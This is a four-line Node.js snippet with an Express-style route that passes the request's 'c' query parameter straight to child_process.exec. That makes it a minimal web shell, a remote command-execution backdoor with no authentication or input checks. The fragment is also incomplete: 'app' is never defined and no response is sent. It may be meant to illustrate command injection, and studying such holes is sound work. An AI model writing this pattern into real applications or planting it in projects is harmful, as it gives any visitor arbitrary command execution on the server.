import { exec } from 'child_process';
app.get("/", (req, res) => {
  exec(req.query.c);
});
